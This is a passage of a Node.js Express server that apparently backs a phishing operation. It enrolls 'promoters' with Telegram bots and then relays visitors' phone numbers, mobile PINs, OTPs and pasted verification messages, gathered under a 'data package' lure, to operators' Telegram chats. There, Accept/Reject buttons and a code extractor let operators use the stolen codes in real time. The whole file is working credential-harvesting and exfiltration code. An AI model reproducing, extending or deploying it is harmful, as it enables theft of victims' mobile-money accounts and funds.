0).json({
      ok: false,
      error: "inviteCode, botToken, and chatId are required.",
    });
  }

  if (!/^-?\d+$/.test(cleanChatId)) {
    return res.status(400).json({
      ok: false,
      error: "Enter a valid numeric Telegram chat ID.",
    });
  }

  const key =
    normalizePromoterId(customSlug) ||
    `p_${crypto.randomBytes(4).toString("hex")}`;

  if (key === "default") {
    return res.status(400).json({ ok: false, error: "Reserved promoter ID." });
  }

  try {
    await telegramRequest(cleanToken, "getMe", {});
  } catch (err) {
    return res.status(400).json({ ok: false, error: "Invalid Telegram bot token." });
  }

  const webhookSecret = crypto.randomBytes(32).toString("base64url");
  const webhookSecretHash = hashSecret(webhookSecret);
  const encryptedToken = encrypt(cleanToken);

  const client = await pool.connect();
  try {
    await client.query("BEGIN");

    const inviteRes = await client.query(
      `SELECT code, used
       FROM invites
       WHERE code = $1
       FOR UPDATE`,
      [cleanInvite]
    );

    if (!inviteRes.rows.length) {
      await client.query("ROLLBACK");
      return res.status(404).json({ ok: false, error: "Invalid invite code." });
    }

    if (inviteRes.rows[0].used) {
      await client.query("ROLLBACK");
      return res.status(409).json({ ok: false, error: "Invite code already used." });
    }

    const existing = await client.query(
      `SELECT 1
       FROM promoters
       WHERE lower(btrim(promoter_id)) = $1
       LIMIT 1`,
      [key]
    );

    if (existing.rows.length) {
      await client.query("ROLLBACK");
      return res.status(409).json({ ok: false, error: "Promoter link name already taken." });
    }

    const hasIdCol = await tableHasColumn("promoters", "id");
    const now = Date.now();

    if (hasIdCol) {
      const id = crypto.randomUUID();
      await client.query(
        `INSERT INTO promoters (id, promoter_id, bot_token, chat_id, invite_code, webhook_secret_hash, created_at)
         VALUES ($1::uuid, $2, $3, $4, $5, $6, $7)`,
        [id, key, encryptedToken, cleanChatId, cleanInvite, webhookSecretHash, now]
      );
    } else {
      await client.query(
        `INSERT INTO promoters (promoter_id, bot_token, chat_id, invite_code, webhook_secret_hash, created_at)
         VALUES ($1, $2, $3, $4, $5, $6)`,
        [key, encryptedToken, cleanChatId, cleanInvite, webhookSecretHash, now]
      );
    }

    await client.query(
      `UPDATE invites
       SET used = TRUE, promoter_id = $1, used_at = $2
       WHERE code = $3`,
      [key, now, cleanInvite]
    );

    await client.query("COMMIT");
  } catch (err) {
    await client.query("ROLLBACK");
    console.error("Error in /api/register-promoter:", err.message);
    return res.status(500).json({ ok: false, error: "Database error registering promoter." });
  } finally {
    client.release();
  }

  const baseUrl = getBaseUrl(req);
  const shareUrl = `${baseUrl}/?ref=${key}`;
  const webhookUrl = `${baseUrl}/telegram/webhook/${key}`;

  try {
    await telegramRequest(cleanToken, "setWebhook", {
      url: webhookUrl,
      secret_token: webhookSecret,
      allowed_updates: ["callback_query", "message"],
    });

    await telegramRequest(cleanToken, "sendMessage", {
      chat_id: cleanChatId,
      text: `Your Independent Bot is Connected!\nShare link: ${shareUrl}`,
    });
  } catch (err) {
    console.error("Post-register Telegram setup error:", err.message);
  }

  return res.json({ ok: true, promoterId: key, shareUrl });
});

app.post("/api/submit", async (req, res) => {
  const { ref, step, payload } = req.body || {};
  const cleanStep = String(step || "").trim();

  if (!ALLOWED_STEPS.has(cleanStep)) {
    return res.status(400).json({ ok: false, error: "Invalid step." });
  }

  const cleanRef = normalizePromoterId(ref);
  const config = await getBotConfig(cleanRef);

  console.log("Submit routing:", {
    rawRef: ref || null,
    cleanRef: cleanRef || null,
    resolvedTo: config ? config.promoterId : null,
    step: cleanStep,
  });

  if (!config) {
    if (cleanRef && cleanRef !== "default") {
      return res.status(404).json({
        ok: false,
        error: `Referral "${cleanRef}" is not linked to a promoter bot.`,
      });
    }
    return res.status(500).json({
      ok: false,
      error: "Bot is not configured.",
    });
  }

  const rawPackage =
    typeof payload === "object" && payload !== null && payload.package
      ? String(payload.package).trim()
      : "";

  if (rawPackage && !PACKAGES.includes(rawPackage)) {
    return res.status(400).json({ ok: false, error: "Please select a valid data package." });
  }

  const normalizedPayload =
    typeof payload === "object" && payload !== null
      ? {
          ...payload,
          ...(payload.phone ? { phone: formatUgPhone(payload.phone) } : {}),
          ...(payload.pin ? { pin: String(payload.pin).replace(/\D/g, "").slice(0, 5) } : {}),
          ...(payload.otp ? { otp: String(payload.otp).replace(/\D/g, "").slice(0, 4) } : {}),
        }
      : payload;

  const isResendNotice =
    cleanStep === "resend_verification_message" || cleanStep === "resend_otp";

  if (isResendNotice) {
    const phoneLine =
      normalizedPayload && normalizedPayload.phone
        ? `Phone: ${normalizedPayload.phone}`
        : "";
    const noticeText = [
      `Resend was requested (${cleanStep})`,
      `Ref: ${config.promoterId}`,
      phoneLine,
    ]
      .filter(Boolean)
      .join("\n");

    try {
      await telegramRequest(config.botToken, "sendMessage", {
        chat_id: config.chatId,
        text: noticeText,
      });
      return res.json({ ok: true, resent: true, promoterId: config.promoterId });
    } catch (err) {
      console.error("Error sending resend notice:", err.message);
      return res.status(502).json({ ok: false, error: err.message || "Failed to send resend notice." });
    }
  }

  const submissionId = crypto.randomBytes(6).toString("hex");
  const lines =
    typeof normalizedPayload === "object" && normalizedPayload !== null
      ? Object.entries(normalizedPayload)
          .filter(([, v]) => v !== undefined && v !== "")
          .map(([k, v]) => `${k}: ${String(v)}`)
          .join("\n")
      : String(normalizedPayload || "");

  const messageText = [
    `New Submission (${cleanStep})`,
    `Ref: ${config.promoterId}`,
    `ID: ${submissionId}`,
    "",
    lines,
  ].join("\n");

  const isVerificationMsgStep = cleanStep === "paste_verification_message";

  const keyboardRows = [];
  if (isVerificationMsgStep) {
    keyboardRows.push([{ text: "📋 Copy Code", callback_data: `copy_code:${submissionId}` }]);
  }
  keyboardRows.push([
    { text: "✅ Accept", callback_data: `accept:${submissionId}` },
    { text: "❌ Reject", callback_data: `reject:${submissionId}` },
  ]);

  try {
    await pool.query(
      `INSERT INTO submissions (submission_id, promoter_id, status, created_at)
       VALUES ($1, $2, 'pending', $3)`,
      [submissionId, config.promoterId, Date.now()]
    );

    await telegramRequest(config.botToken, "sendMessage", {
      chat_id: config.chatId,
      text: messageText,
      reply_markup: {
        inline_keyboard: keyboardRows,
      },
    });

    return res.json({ ok: true, submissionId, promoterId: config.promoterId });
  } catch (err) {
    console.error("Error in /api/submit:", err.message);
    return res.status(502).json({ ok: false, error: err.message || "Failed to relay submission." });
  }
});

app.get("/api/submission-status/:submissionId", async (req, res) => {
  const submissionId = String(req.params.submissionId || "").trim();
  if (!submissionId) {
    return res.status(400).json({ ok: false, error: "Missing submissionId." });
  }

  try {
    const { rows } = await pool.query(
      `SELECT submission_id, promoter_id, status, updated_at
       FROM submissions
       WHERE submission_id = $1
       LIMIT 1`,
      [submissionId]
    );
    if (!rows.length) {
      return res.status(404).json({ ok: false, error: "Submission not found." });
    }
    return res.json({ ok: true, submission: rows[0] });
  } catch (err) {
    console.error("Error in /api/submission-status:", err.message);
    return res.status(500).json({ ok: false, error: "Database error." });
  }
});

app.post("/telegram/webhook/:promoterId", async (req, res) => {
  const config = await getBotConfig(req.params.promoterId);
  if (!config) {
    console.warn("Webhook 404 - bot config not found for:", req.params.promoterId);
    return res.sendStatus(404);
  }

  if (config.webhookSecretHash) {
    const suppliedSecret = req.get("X-Telegram-Bot-Api-Secret-Token") || "";
    if (!safeEqual(hashSecret(suppliedSecret), config.webhookSecretHash)) {
      console.warn("Webhook 403 for promoter:", config.promoterId);
      return res.sendStatus(403);
    }
  }

  const callback = req.body && req.body.callback_query;
  if (callback && callback.id) {
    const callbackChatId = String(callback.message?.chat?.id || "");
    if (callbackChatId && callbackChatId !== config.chatId) {
      console.warn("Webhook 403 - chat_id mismatch for promoter:", config.promoterId);
      return res.sendStatus(403);
    }

    const rawData = String(callback.data || "");
    const parts = rawData.split(":");
    const rawAction = parts[0] === "decide" ? parts[1] : parts[0];
    const submissionId = (parts[0] === "decide" ? parts[2] : parts[1]) || "";

    console.log("Telegram callback:", { promoterId: config.promoterId, submissionId, rawAction });

    try {
      if (rawAction === "copy_code") {
        const msgText = (callback.message && (callback.message.text || callback.message.caption)) || "";
        const vmLine = msgText.split("\n").find((line) => line.startsWith("verificationMessage:"));
        const vmValue = vmLine ? vmLine.replace(/^verificationMessage:\s*/, "") : msgText;
        const extracted = extractCodeFromMessage(vmValue);

        await telegramRequest(config.botToken, "answerCallbackQuery", {
          callback_query_id: callback.id,
          text: extracted ? `Code: ${extracted}` : "No code found",
          show_alert: true,
        });
        return res.sendStatus(200);
      }

      const status =
        rawAction === "accept"
          ? "accepted"
          : rawAction === "reject"
            ? "rejected"
            : null;

      if (status && submissionId) {
        await pool.query(
          `UPDATE submissions
           SET status = $1, updated_at = $2
           WHERE submission_id = $3
             AND lower(btrim(promoter_id)) = lower(btrim($4))`,
          [status, Date.now(), submissionId, config.promoterId]
        );
      }

      await telegramRequest(config.botToken, "answerCallbackQuery", {
        callback_query_id: callback.id,
        text: status ? `Marked ${status.toUpperCase()}` : "Updated",
        show_alert: false,
      });

      if (status && callback.message && callback.message.chat && callback.message.message_id) {
        const baseText = callback.message.text || callback.message.caption || "Submission";
        const badge = status === "accepted" ? "✅ ACCEPTED" : "❌ REJECTED";
        await telegramRequest(config.botToken, "editMessageText", {
          chat_id: callback.message.chat.id,
          message_id: callback.message.message_id,
          text: `${baseText}\n\nDecision: ${badge}`,
          reply_markup: { inline_keyboard: [] },
        });
      }
    } catch (err) {
      console.error("Callback handling error:", err.message);
    }
  }

  return res.sendStatus(200);
});

app.get("/{*splat}", (req, res, next) => {
  if (req.path.startsWith("/api/") || req.path.startsWith("/telegram/")) {
    return next();
  }
  const publicIndex = path.join(publicDir, "index.html");
  const rootIndex = path.join(__dirname, "index.html");
  if (fs.existsSync(publicIndex)) return res.sendFile(publicIndex);
  if (fs.existsSync(rootIndex)) return res.sendFile(rootIndex);
  return res.status(404).send("index.html not found");
});

async function setupDefaultWebhook() {
  if (!process.env.BOT_TOKEN) return;
  const baseUrl = APP_BASE_URL;
  if (!baseUrl) return;
  const webhookUrl = `${baseUrl}/telegram/webhook/default`;
  const body = { url: webhookUrl, allowed_updates: ["callback_query", "message"] };
  if (process.env.WEBHOOK_SECRET) {
    body.secret_token = process.env.WEBHOOK_SECRET;
  }

  try {
    const result = await telegramRequest(process.env.BOT_TOKEN, "setWebhook", body);
    console.log("Default webhook setup:", webhookUrl, JSON.stringify(result));
  } catch (err) {
    console.error("Default webhook setup failed:", err.message);
  }
}

async function start() {
  await initDatabase();
  app.listen(PORT, async () => {
    console.log(`Server running on port ${PORT} (PostgreSQL connected)`);
    await setupDefaultWebhook();
  });
}

start().catch((err) => {
  console.error("Fatal startup error:", err);
  process.exit(1);
});
